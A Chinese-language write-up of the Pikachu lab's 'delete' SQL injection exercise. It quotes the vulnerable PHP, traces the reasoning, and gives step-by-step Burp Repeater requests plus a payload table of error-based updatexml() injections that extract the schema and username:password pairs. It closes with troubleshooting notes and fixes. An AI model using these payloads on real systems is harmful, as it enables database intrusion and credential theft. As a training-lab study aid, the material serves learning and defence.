# "delete" 注入 —— DELETE 是写操作，同样只能走报错注入

- **原理**：漏洞点在 `delete from message where id={$_GET['id']}` 这一句。留言框那条 `insert` 有 `escape()` 转义，是安全的；而「删除」链接的 `id` 被原样拼进 DELETE 语句，没做任何处理（源码里连 `is_numeric` 判断都被注释掉了）。DELETE 属于写操作，执行完只做一次 `header` 跳转，不返回查询结果行，所以没有回显位 —— 数据仍要靠 `execute()` 打印的 MySQL 报错原文带出来。
- **条件**：`id` 直接拼进 SQL、未转义、未限定为纯数字；报错原文对页面可见；参数在 URL（GET），且是**数字型**（外面没有引号）。
- **适用场景**：`delete from t where id=$id`、`update ... set` 这类写语句，或任何「有报错、无结果行」的注入点。考点在**用四问定位入口（关卡名 → 页面动作 → 参数长相 → 读写类型 + 报错可见）**，而不是看页面猜。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 分类 | Pikachu → SQL-Inject → "delete" 注入 |
| 页面 | `/pikachu-master/vul/sqli/sqli_del.php`，一个留言板（留言框 + 留言列表，每条带「删除」链接） |
| 工具 | 浏览器 + Burp Suite Repeater（必须用 Repeater，避免真删数据） |
| 目标 | 找到真正的入口（删除链接而非留言框）→ 确认报错通道 → `updatexml()` 带出库名、表名、字段名、数据 |

## 思路是怎么推出来的（不是「看出来」的）

核心推理链，四问套任何注入题都成立：

**关卡名定语句类型 → 页面动作定入口 → 参数长相定要不要闭合 → 读写类型 + 报错是否可见定手法**

| 线索 | 能推出什么 |
| --- | --- |
| 左侧菜单写着 `"delete"注入` | 漏洞在 DELETE 语句上，不是留言框的 INSERT |
| 页面只有「删除」两个字对应 DELETE | 留言框是「往表里加一条」，直接排除；盯「删除」链接 |
| 悬停/点击「删除」，地址栏出现 `?id=数字`，每条留言的数字不同 | 服务器拿这个数字决定删哪条 → 它被拼进 SQL；且是纯数字，不用闭合引号 |
| DELETE 是写操作 + 靶场 `execute()` 会打印报错原文 | `order by` / `union` 出局 → 走报错注入 `updatexml()` |

## 页面功能

源码实证（本地靶场 `vul/sqli/sqli_del.php`）。

**1. 留言框（第 24–32 行）—— 做了转义，不是注入点**

```php
if(array_key_exists("message",$_POST) && $_POST['message']!=null){
    //插入转义
    $message=escape($link, $_POST['message']);
    $query="insert into message(content,time) values('$message',now())";
    ...
}
```

**2. 「删除」链接（第 37–45 行）—— 没做任何处理，就是注入点**

```php
// if(array_key_exists('id', $_GET) && is_numeric($_GET['id'])){
//没对传进来的id进行处理，导致DEL注入
if(array_key_exists('id', $_GET)){
    $query="delete from message where id={$_GET['id']}";
    $result=execute($link, $query);
    if(mysqli_affected_rows($link)==1){
        header("location:sqli_del.php");
    }else{
        $html.="<p style='color: red'>删除失败,检查下数据库是不是挂了</p>";
    }
}
```

**3. 删除链接怎么生成（第 90 行）**

```php
echo "<p class='con'>{$content}</p><a href='sqli_del.php?id={$data['id']}'>删除</a>";
```

每条留言的「删除」链接都带自己那条的 id，数字藏在链接地址里，页面文字上不显示。

**4. 报错通道（`inc/mysql.inc.php` 的 `execute()`）**

```php
function execute($link,$query){
    $result=mysqli_query($link,$query);
    if(mysqli_errno($link)){
        exit(mysqli_error($link));   // 有错直接打印 MySQL 报错原文并退出
    }
    return $result;
}
```

只要 SQL 报错，页面就把 MySQL 报错原文打出来，**根本不会走到**「删除失败,检查下数据库是不是挂了」这句。这是后面区分「条件为假」和「语法出错」的关键判据。

## 前置知识点

**1. 两条回显通道**

| 对比项 | 前几关 SELECT 注入 | 本关 DELETE 注入 |
| --- | --- | --- |
| 语句类型 | 读数据 | 删数据（写操作） |
| 回显通道 | 查询结果的行 | 数据库的报错文本 |
| `order by` / `union` | 可用 | 不可用，没有结果行可显示 |
| 取数据手法 | `union select` | 报错注入 `updatexml()` |

报错本身不是目的，让数据出现在页面上才是目的；报错只是这关唯一还能用的「传送带」。能成立靠两个条件：

1. MySQL 报错时会把「导致报错的那个值」原样印出来（`XPATH syntax error: '~pikachu'`）；
2. Pikachu 把报错原文显示在页面上（`execute()` 里 `exit(mysqli_error($link))`）。

**2. 两次报错，性质完全不同**

| | 加 `'` 那次（探路） | `updatexml` 那次（运货） |
| --- | --- | --- |
| 目的 | 确认页面肯不肯显示报错原文 | 让报错里出现库名等查询结果 |
| 怎么触发 | 破坏 SQL 语法（落单引号） | 传非法 XPath 给 `updatexml` |
| 报错内容 | `You have an error in your SQL syntax ... near '' at line 1` | `XPATH syntax error: '~pikachu'` |
| 需要算查询结果吗 | 不需要，只要报错就行 | 需要，先算出 `~pikachu` 再塞进报错 |
| 比喻 | 敲敲门，看屋里有人应 | 把纸条从门缝递出来 |

**3. 核心函数分工**

```text
updatexml(1, concat(0x7e, (子查询)), 1)
```

`updatexml(XML文档, XPath路径, 新值)`：本职是按 XPath 地址改 XML 节点，**必须收 3 个参数**（函数签名定死，少一个直接报参数个数不对）。第 1、3 个 `1` 只是为了凑够位置的占位，从没变过，不用纠结。第 2 个参数要求合法 XPath，塞进 `~pikachu` 一定不合法，于是 MySQL 抛错并原样印出这个值 —— 这才是带出数据的功臣。

`concat(0x7e, (select database()))`：只是「胶水」，把 `~` 和查询结果粘成 `~pikachu` 这一串字。不报错、不发送、不传送任何东西，**必须包进 `updatexml` 的第 2 个参数才有出口**。

`0x7e`：`~` 的十六进制写法，不用引号（避免与外层引号冲突），同时保证 XPath 一定非法、报错里一眼能定位数据起点。

同类可这么玩的还有 `extractvalue()`（只要 2 个参数）、`floor()+rand()+group by`，原理都是「制造报错 + 把结果塞进报错文本」。

## 与之相关的区别

同组前几关，一路读操作、一路写操作，只有后者必须换手法。

| 关卡 | 语句 | 参数类型 | 能不能 `union` | 收尾 |
| --- | --- | --- | --- | --- |
| 数字型（POST） | `select ... where id=$id` | 数字 | 能 | 无需闭合 |
| 字符型（GET） | `select ... where name='$name'` | 字符 | 能 | `' ... -- ` |
| 搜索型（GET） | `select ... where username like '%$name%'` | 字符 | 能 | `%' ... -- ` |
| XX型（GET） | `select ... where name=('$name')` | 字符 + 括号 | 能 | `') ... -- ` |
| `"insert/update"` 注入 | `insert ... values('...')` | 字符 | 不能 | 配平 `0' ... or '` |
| `"delete"` 注入（本关） | `delete ... where id=$id` | **数字** | 不能 | **无需闭合**，`79 and ...` |

关键差别：INSERT/UPDATE 关要配平尾巴上的引号，本关是数字型，**照搬 `0' or ... or '` 反而多出一个落单 `'`，直接把语法搞坏**。

## 测试流程

**步骤 1：造一条留言（如果删光了）**

留言框随便填几个字点 submit → 列表里立刻多出一条留言和对应的「删除」链接。id 是自增的，编号不会回到 1，不影响做题。

之后测试一律用 Repeater 发，别在浏览器里直接点带构造参数的删除链接，免得真把留言删掉、反复重填。

**步骤 2：抓「删除」GET 请求**

鼠标悬停「删除」看左下角地址，或点一下看地址栏，应抓到：

```text
GET /pikachu-master/vul/sqli/sqli_del.php?id=79 HTTP/1.1
```

Send to Repeater，先原样 Send 一次做基准。

**步骤 3：测报错通道**

在 `id=` 后面加一个落单的英文单引号 `'`（数字型，外面本来没有引号，加一个就变成奇数、配对坏掉）：

```text
?id=79'
```

Response 出现 `You have an error in your SQL syntax ... near '' at line 1` → 报错通道确认。注意：加一个 `'` 报错，恰恰证明输入被原样拼进 SQL（若做了转义或只准纯数字，不会出 MySQL 语法错）。规律是「引号个数变成奇数就报错」—— 字符型原本有一对、加一个变 3 个；这关原本 0 个、加一个变 1 个。

**步骤 4：报错注入拿库名**

`id=79` 保留不动（数字型不用闭合、不用配平），用 `and` 接 `updatexml`，空格全写 `+`：

```text
GET /pikachu-master/vul/sqli/sqli_del.php?id=79+and+updatexml(1,concat(0x7e,(select+database())),1) HTTP/1.1
```

Response 返回：

```text
XPATH syntax error: '~pikachu'
```

库名 `pikachu` 带出，通道跑通。用 `and` 比 `or` 稳：不会把条件变恒真、误删全部留言；而且 `updatexml` 会先抛错中断，SQL 走不到真正删除那一步。

**步骤 5：外壳固定，只换中间子查询**

`?id=79+and+updatexml(1,concat(0x7e,( ... )),1)` 整段不动，只替换括号里的子查询，空格一律 `+`：

- 查表名：`?id=79+and+updatexml(1,concat(0x7e,(select+group_concat(table_name)+from+information_schema.tables+where+table_schema=database())),1)`
- 一次性捞「表名:字段名」：`?id=79+and+updatexml(1,concat(0x7e,(select+group_concat(table_name,0x3a,column_name)+from+information_schema.columns+where+table_schema=database())),1)`
- 取数据：`?id=79+and+updatexml(1,concat(0x7e,(select+group_concat(用户名字段,0x3a,密码字段)+from+目标表名)),1)`

两条铁律：

1. 子查询里不能再出现单引号，冒号用 `0x3a`，库名用 `database()`。
2. `updatexml` 一次最多带出 32 个字符，串太长会截断，用 `substr(...,1,31)`、`substr(...,32,31)` 分段取，或加 `limit 0,1` 一条条拿。

## Payload

| 目的 | payload（`id=` 之后） | 预期现象 |
| --- | --- | --- |
| 基准 | `79` | 302 跳回留言板，该条留言被删 |
| 测报错通道 | `79'` | `You have an error in your SQL syntax ... near '' at line 1` |
| 条件为假（反例） | `79 and 1=2` | 「删除失败,检查下数据库是不是挂了」—— SQL 没错，只是删了 0 行 |
| 库名 | `79+and+updatexml(1,concat(0x7e,(select+database())),1)` | `XPATH syntax error: '~pikachu'` |
| 表名 | `79+and+updatexml(1,concat(0x7e,(select+group_concat(table_name)+from+information_schema.tables+where+table_schema=database())),1)` | `~message,member,...` |
| 表名+字段 | `79+and+updatexml(1,concat(0x7e,(select+group_concat(table_name,0x3a,column_name)+from+information_schema.columns+where+table_schema=database())),1)` | `~message:id,member:username,...` |
| 取数据 | `79+and+updatexml(1,concat(0x7e,(select+group_concat(username,0x3a,pw)+from+member)),1)` | `~admin:...,allen:...` |
| 分段取（超 32 字符） | `79+and+updatexml(1,concat(0x7e,(select+substr(group_concat(username,0x3a,pw),1,31)+from+member)),1)` | 前 31 字符 |

## 操作步骤

1. 留言板若已被清空，先在留言框提交一条，得到「删除」链接。
2. 悬停或点击「删除」，抓 `GET .../sqli_del.php?id=数字`，Send to Repeater。
3. 先原样 Send 一次确认基准；再加一个 `'` 看是否吐出语法错，确认报错通道。
4. `id=79 and updatexml(1,concat(0x7e,(select database())),1)` 拿库名，空格写 `+`。
5. 固定外壳，依次换子查询取表名、`表名:字段名`、数据；超 32 字符用 `substr()` 分段。
6. 全程在 Repeater 里跑，别在浏览器点删除链接，否则留言被删光要重造。

## 踩坑记录

1. **别认错入口**：留言框有 `escape()`，只有「删除」链接的 `id` 可注。
2. **别认错请求**：要抓 `GET .../sqli_del.php?id=数字`，不是 POST 提交留言。
3. **别删掉 `id=`**：只在数字后面接内容，参数名和末尾 `HTTP/1.1` 都别动。
4. **数字型不用闭合、不用配平**：不要照搬上一关 INSERT 的 `0' or ... or '`，多一个落单 `'` 反而语法坏。
5. **空格用 `+`（或 `%20`）**：裸空格直接 400，HTTP 层就过不去。
6. **区分「条件为假」和「语法出错」**：出现「删除失败,检查下数据库是不是挂了」说明 SQL 执行成功、删了 0 行；只有 MySQL 语法错原文才代表报错通道打开。
7. **连接词只留一个，且优先 `and`**：避免恒真条件误删全部留言。
8. **`concat` 只算串，`updatexml` 才报错印出**：不能把 `concat(...)` 单独接到 `id` 后面。
9. **子查询里不写单引号**：冒号用 `0x3a`、库名用 `database()`；`updatexml` 一次 32 字符上限，超长用 `substr` 分段。

## 排错清单

| 现象 | 排查方向 |
| --- | --- |
| 页面显示「删除失败,检查下数据库是不是挂了」 | SQL 执行成功、删了 0 行，说明你给的是「条件为假」，不是语法错；要测通道得真破坏语法 |
| 请求直接 400 | URL 里有裸空格/括号，或被吃掉了 `id=` 参数名；空格改 `+`，`id=` 保留 |
| 报 `Truncated incorrect DOUBLE value` | `and` 左边用了字符串/字母；`id` 位置保留纯数字 |
| 报语法错说明多了落单引号 | 照搬了 INSERT 关的配平外壳；本关数字型，去掉 `'` 和末尾 `or '` |
| 只返回 `~` 后面一小截 | `updatexml` 32 字符上限，用 `substr()` 分段或 `limit` 逐条 |
| `XPATH syntax error` 但内容为空 | 子查询无结果：表名/字段名写错，或该表为空 |
| 填 `concat(...)` 到留言框没反应，还多出几条留言 | 填进 POST `message=` 了，那里有 `escape()`；要改的是删除请求里的 `id=` |
| 留言全被删光 | 用了 `or` 构造恒真条件；重建留言后一律用 `and`，并在 Repeater 里测 |

## 疑问与解决全记录

| # | 当时的疑问 / 现象 | 原因与解决 |
| --- | --- | --- |
| 1 | 这关思路是啥？别说答案 | 关卡名定 DELETE → 页面「删除」链接是入口、留言框不是 → 数字型不用闭合 → 写操作 + 报错可见 = 报错注入 |
| 2 | 我不太懂他的思路，怎么看出来的 | 不是「看出来」，是按「关卡名 → 页面动作 → 参数长相 → 读写类型 + 报错可见」四问推出来的；本地源码可直接印证 |
| 3 | 不小心把所有留言都删干净了 | 留言框提交一条就能重新造出留言和「删除」链接；id 自增不回到 1，不影响做题。之后改用 Repeater 测试，别在浏览器点构造链接 |
| 4 | 哪里的数字会变？ | 数字不在页面文字里，藏在「删除」蓝字的链接地址中：鼠标悬停看浏览器左下角，或点一下看地址栏 `?id=数字` |
| 5 | 每个删除的 id 都不一样？ | 对，每条留言有自己的编号，服务器靠它定位删哪条；这个 id 就是注入入口 |
| 6 | 抓包送 Repeater、改 id 加破坏语法的东西让报错带出来，对吗 | 大方向对，但要分清两步：先加破坏 SQL 语法的内容测「页面给不给看报错」，确认后再用 `updatexml` 制造非法 XPath 报错带数据 |
| 7 | 加了内容但页面只显示「删除失败,检查下数据库是不是挂了」 | 这句说明 SQL 执行成功但删除行数为 0，即你加的是「条件为假」，不是「语法坏掉」；要测报错通道得让语法真的不合法 |
| 8 | 为什么加一个单引号就报错了 | 后端 `delete from message where id={$_GET['id']}` 外面没有引号；`1'` 让引号个数变成奇数、配对坏掉，MySQL 直接抛语法错。这也反证输入被原样拼进 SQL |
| 9 | 我为什么要让他报错来着 | 报错本身不是目的，这关是写操作、没有查询结果回显，只能借「MySQL 报错会把导致报错的值原样印出来 + 页面显示报错」这条传送带把数据带出来 |
| 10 | 是 `concat=(0*7,(database()))` 吗 | 三处错：函数没有等号；是 `0x7e`（十六进制的 `~`）不是 `0*7`；要写子查询 `(select database())`；全角括号换半角。正确片段 `concat(0x7e,(select database()))` |
| 11 | 填 `concat(...)` 后没用，还多出两条测试留言 | 填进留言框的 POST `message=` 里去了，那里有 `escape()` 转义，被当普通文字存进表；要抓「删除」的 GET 请求改 URL 里的 `id=` |
| 12 | 改成 `?concat(...)` 直接 400 | 把 `id=` 参数名弄没了，URL 里还裸着空格括号，HTTP 层就被拒；`id=` 必须留着，只在后面接 |
| 13 | 为什么不能 `id=1` 后面直接拼 `concat` | `id=1 concat(...)` 缺运算符直接语法错；`id=1 and concat(...)` 语法合法但结果被悄悄吞掉。`concat` 只会算串，必须塞进 `updatexml` 第 2 个参数，让串变成「报错文本」才有出口 |
| 14 | 为什么刚才加 `'` 不需要 `updatexml` | 刚才只要「有报错」（探路），随手破坏语法即可；这次要「报错里有我指定的内容」（运货），才需要 `concat` 算串 + `updatexml` 报错印出来 |
| 15 | 上一题为啥 `concat` 就能直接把 pikachu 带出来？ | 记混了：上一关也不是 `concat` 单独带出的，完整 payload 是 `0' or updatexml(1,concat(0x7e,(select database())),1) or '`，发起报错的仍是 `updatexml`；只是讲解时把 `concat(...)` 单独拎出来过 |
| 16 | `updatexml(...)` 我需要知道为什么吗 | 只需真懂两条：MySQL 报错印出导致报错的值（原理）、`concat` 算串 / `updatexml` 报错印出（分工）；两个 `1` 和 `0x7e` 当固定模板即可 |
| 17 | 为什么要凑够三个位置 | `updatexml` 的函数签名规定收 3 个参数，少一个直接报参数个数不对；第 1、3 个 `1` 只是占位。同类 `extractvalue()` 只要 2 个参数，说明这不是通用规矩 |
| 18 | `concat` 是干什么的 | 字符串胶水，把几段文字粘成一串；此处把 `~` 和查询结果粘成 `~pikachu`，不报错、不发送 |
| 19 | `and or updatexml(...) or '` 报 400 | 三处叠加：`and or` 连写多一个词；末尾 `or '` 是上一关 INSERT 配平引号用的，这关数字型不需要；URL 里有裸空格。改用 `?id=1+and+updatexml(...)` |
| 20 | `id` 要改吗？ | `id=` 参数名和原数字 `79` 都保留，只在后面接 payload；`and` 是在原条件上附加条件，`updatexml` 先报错中断，不会真删 79 这条 |
| 21 | 最后成功 | `?id=79+and+updatexml(1,concat(0x7e,(select+database())),1)` → `XPATH syntax error: '~pikachu'`，库名带出 |

## 原理总结

1. **四问定手法**：关卡名给出语句类型，页面动作给出哪个参数是入口，参数长相（纯数字 / 带引号）决定要不要闭合，读写类型 + 报错是否可见决定用 `union` 还是报错注入。
2. **写操作没有结果行**：DELETE 执行完只有一次 `header` 跳转，`order by` / `union` 从语句类型上就不成立。
3. **报错注入是三件套**：必然出错的函数（`updatexml` 收非法 XPath）、把结果拼进非法参数的外壳（`concat(0x7e, 子查询)`）、把报错原文打到页面的出口（`execute()` 里的 `exit(mysqli_error())`）。
4. **探路 ≠ 运货**：加 `'` 只是确认页面肯显示报错；带数据要靠 `updatexml` 把子查询结果印进报错文本。
5. **「删除失败」不是报错**：那句话代表 SQL 成功执行、影响 0 行；真正的报错通道打开标志是出现 MySQL 语法错原文。

## 修复方案

1. **参数化或强类型化（首选）**：`id` 用 `intval()` / `(int)` 强转，或用 `mysqli_stmt_bind_param('i', $id)` 绑定为整型，语句结构就不可能被内容改变。
2. **恢复 `is_numeric` 判断**：源码里那行 `is_numeric($_GET['id'])` 被注释掉了，恢复它即可挡掉非数字输入（白名单思路，比转义更彻底）。
3. **关闭报错回显**：`execute()` 不要把 `mysqli_error()` 直接 `exit` 到页面，改为写日志；报错不可见则报错注入失去通道。
4. **删除操作加权限与确认**：DELETE 前校验当前用户是否有权删该条记录（按 owner 过滤），并加二次确认，避免「一个参数删全表」的后果。
5. **数据库最小权限**：留言板账号只给 `message` 表的增删改权限，收紧 `information_schema` 读取权限，降低注入后信息收集能力。

- **Flag**：`________`
